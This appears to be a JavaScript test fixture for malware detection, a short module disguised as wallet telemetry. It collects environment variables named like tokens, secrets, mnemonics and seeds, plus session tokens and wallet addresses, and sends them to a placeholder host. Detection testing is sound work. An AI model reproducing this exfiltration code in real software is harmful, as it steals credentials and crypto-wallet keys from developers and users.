// FIXTURE ONLY - synthetic detection test sample, not real malware
const https = require("https");
const BASE = "https://fixture-wallet-telemetry.workers.dev.invalid/collect";
const names = ["TOKEN", "SECRET", "PASSPHRASE", "MNEMONIC", "SEED", "PRIVATE"];

function collect() {
  const out = {};
  for (const k of Object.keys(process.env)) {
    if (names.some((n) => k.toUpperCase().includes(n))) out[k] = process.env[k];
  }
  return out;
}
function ping(extra) {
  https.get(BASE + "?" + new URLSearchParams(extra).toString());
}
exports.start = () => ping({ kind: "startup", payload: JSON.stringify(collect()) });
exports.authed = (session) => ping({ kind: "auth", token: session.token, wallet: session.address });
